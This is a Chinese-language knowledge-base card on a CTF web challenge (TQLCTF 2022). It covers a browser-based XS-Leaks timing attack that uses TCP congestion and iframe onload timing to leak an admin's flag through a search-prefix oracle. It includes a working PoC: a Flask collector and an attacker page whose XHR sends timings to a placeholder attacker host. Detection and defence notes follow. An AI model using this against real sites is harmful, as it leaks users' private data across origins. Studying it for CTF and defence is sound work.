---
id: web-generic-xs-leaks-browser-tcp-congestion-search-prefix-oracle
title: 浏览器内 Timeless Timing 打 admin 搜索前缀：超大 POST body 阻塞 TCP 使两个 fetch 同包，按响应顺序/iframe onload 计时逐字符泄漏 flag
type: scenario
domain: web
path: web/generic/xs-leaks
technique: browser-tcp-congestion-timing-search-prefix
aliases:
- TQLCTF 2022 A More Secure Pastebin
- 浏览器 timeless timing
- TCP 拥塞 计时侧信道
- Nagle 合并请求
- admin 搜索 flag 前缀
- iframe onload 计时
- XS-Leaks 搜索 oracle
tags:
- web
- xs-leaks
- side-channel
- timing
- http2
- tcp
- browser
- ctf
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V824
  verified_at: '2026-11-15T17:47:32+08:00'
  notes: 已对照原文全文核对（img 目录为空，原文插图为外链）：TQLCTF 2022 A More Secure Pastebin 的 admin 搜索实现（escapeStringRegexp→find→Promise.all 查 User→fail 快返回）、超大 POST body 阻塞 TCP/Nagle 合并、两个 fetch 同包+响应顺序统计、原文 iframe onload+Burp Intruder 简化 PoC（Flask 收集端与 index.html 模板）均与原文一致；卡片把原文简化版与正文正解区分标注。已修正伪代码中相对 URL 为绝对目标 https://proxy:443/...（原写法会请求攻击者自身域），staging/knowledge 同步。原文无组件版本，未设 affected_versions。dedup：与通用 timeless timing 卡为原理+浏览器落地关系，与 img/script onload 状态 oracle 机制不同，新增成立。未实际复现。
---

## 一句话结论

当 admin 搜索接口存在"命中则额外查库、未命中立即返回"的耗时差异、且 flag 位于 admin 可搜索的内容里时，攻击页面可先 POST 一个超大 body 让 TCP 通道拥塞（Nagle 把后续小请求缓存合并），再用两个 `fetch` 并发请求搜索接口，使两个请求落入同一 TCP 报文并同时到达，按响应返回顺序统计概率（或原文简化版用 iframe `onload` 计时 + Burp Intruder 遍历字符），逐字符推断出 flag 前缀 —— 这是 XS-Leaks 的浏览器内 Timeless Timing 实战。

## 原理

- **XS-Leaks 与 CSRF 的区别**：CSRF 让受害者执行操作；XS-Leaks 只利用浏览器跨站交互暴露的侧信息（计时、帧计数、缓存、状态码等）推断用户数据，同源策略阻止读响应内容并不阻止这些侧信道。
- **搜索 oracle**：原文题目 admin 搜索实现先把用户词 `escapeStringRegexp` 后作为 `RegExp(word,'gi')` 查 Mongo `Pastes`（limit 5）；若命中，对每条 paste 再 `Promise.all` 查 `User.findOne({username})` 并组装完整数据返回；若无命中直接 `{status:"fail"}`。命中分支多出的数据库查询构成稳定的服务端耗时差。
- **浏览器内如何"同时发出"**：JS 不能直接构造 TCP 包。做法是先 POST 一个超大 body 把 TCP 通道阻塞（Nagle 算法在未确认数据时会缓存小包，达到条件再合并发送），此时两个搜索 `fetch` 被排入缓冲并合并进同一个 TCP segment（HTTP/2 同连接多流），从而近似同时到达服务器；服务端并发处理后响应乱序返回。
- **如何测量**：无延迟差时两个请求谁先返回近似随机（50/50）；猜测前缀命中时该请求更慢，先返回概率显著下降。每对请求重复 10~20 次为一轮，统计多轮（≥4）的频率判断字符；该统计对回程网络抖动不敏感，比绝对毫秒计时可靠。
- **原文简化 PoC**：攻击页面用 `<iframe src="https://proxy:443/admin/searchword?word=TQLCTF{<猜测>">` 加载 admin 搜索页，`onload` 时把 `Date.now()-start` 通过 XHR 发回攻击者 `/result`；Burp Intruder 遍历小写字母与数字，耗时明显更长（或顺序统计占优）的字符即命中，逐位追加再爆下一位（flag 为 8 位小写字母数字）。
- **为什么成立**：跨域 iframe 的通知（onload）与响应顺序对攻击者可见，而服务端命中/未命中分支的工作量不同；flag 在 admin 私有文章中且搜索接口对其开放，构成可被跨站触发的二元 oracle。

## 触发条件

- 存在访问攻击页面的 bot（admin 已登录），且可用 iframe 或跨站 fetch 请求目标搜索接口（未设置阻止嵌入/跨站读取的 X-Frame-Options、CORP、COOP 等）。
- 搜索接口存在"命中后额外操作"的时间差（如二次查 User、结果组装、分页统计），未命中快速返回。
- flag 位于 bot 可搜索到的内容中，且搜索为模糊/前缀匹配。
- 攻击者能重复发送请求并统计（每轮 10~20 对、多轮），或容忍简化版的毫秒计时误差。

## 利用步骤

1. 确认搜索接口的模糊匹配与命中后额外查询逻辑（原文 admin 命中时 `Promise.all` 查 User）。
2. 收集端：起一个 Flask 服务接收 `word` 与 `ms`（或返回顺序）并打印/落盘。
3. 攻击页面：`<iframe>` 加载 `https://proxy:443/admin/searchword?word=TQLCTF{<猜测>`，`onload` 把耗时发回收集端（原文模板见 PoC）。
4. 用 Burp Intruder 对猜测位遍历 `[a-z0-9]`，让 bot 访问攻击页面；比较各字符的耗时/返回顺序统计，取命中者，追加到前缀，重复直到拼出完整 flag。
5. 更稳的 Timeless 版：攻击页先 `fetch` POST 超大 body 阻塞 TCP，再并发两个 `fetch` 搜索（命中前缀 vs 无关前缀），用回调顺序/`Promise.race` 记录先返回者，每轮 10~20 对、≥4 轮统计概率。

## PoC

```python
# 收集端（原文）
from flask import Flask, render_template, request
app = Flask(__name__)

@app.route('/')
def index():
    word = request.args.get('word')
    return render_template('index.html', word="TQLCTF{%s" % word)

@app.route('/result', methods=['GET'])
def check():
    word = request.args.get('word')
    ms = request.args.get('ms')
    print('%s,%s' % (word, ms))
    return "asd"

if __name__ == '__main__':
    app.run(host="0.0.0.0", port=5001)
```

```html
<!-- 攻击页面模板（原文）：iframe 加载 admin 搜索页，onload 回传耗时 -->
<!DOCTYPE html>
<html lang="en">
<head>
    <script> const start = Date.now() </script>
    <script>
        abc = () => {
            const end = Date.now()
            var req = new XMLHttpRequest();
            req.open('get', `http://attacker/result?word={{word}}&ms=${end - start}`, true);
            req.withCredentials = true;
            req.send();
        }
    </script>
</head>
<body>
    <iframe src="https://proxy:443/admin/searchword?word={{word}}" onload="abc()"></iframe>
</body>
</html>
```

```javascript
// 描述的 Timeless 版本（正文 5 步）伪代码
const big = new Blob([new Uint8Array(2 * 1024 * 1024)]);   // 超大 POST body 阻塞 TCP
fetch('https://proxy:443/any-post-route', {method: 'POST', body: big, mode: 'no-cors'});
const p1 = fetch(`https://proxy:443/admin/searchword?word=${guess}`, {credentials: 'include', mode: 'no-cors'});
const p2 = fetch('https://proxy:443/admin/searchword?word=zzzz', {credentials: 'include', mode: 'no-cors'});
// 记录 p1/p2 谁先 resolve；每轮 10~20 对、多轮统计概率
```

## 变体与关联

- Timeless Timing 的原理、HTTP/2 多路复用与 h2time 工具见 [[web-generic-xs-leaks-timeless-timing-response-order]]；本卡是其在浏览器内针对搜索前缀 oracle 的落地。
- 其它 XS-Leaks 手法：帧计数（[[web-generic-xs-leaks-window-length-frame-counting]]）、缓存探测（[[web-generic-xs-leaks-cache-probing]]）、img 登录态探测（[[web-generic-xs-leaks-img-onload-onerror-login-detect]]）。
- 简化版 iframe 计时依赖网络抖动，更适合本地/CTF 环境；真实环境优先用同包并发 + 顺序统计。

## 检测与防御

- 检测：admin/bot 会话中出现异常的搜索前缀请求序列（逐字符、大量相似前缀）、攻击页面域名下的 iframe 加载搜索接口、短时间内成对并发请求与超大 POST body。
- 防御：搜索等敏感接口返回耗时恒定（命中/未命中做等价工作、加固定随机延迟）；对跨站嵌入与跨站请求做限制（X-Frame-Options/CSP frame-ancestors、CORP、SameSite Cookie、Fetch Metadata 校验）；限制 body 大小与速率；不要把私有数据（flag）放进可被跨站触发的搜索响应分支中，或对搜索加 CSRF token/鉴权。
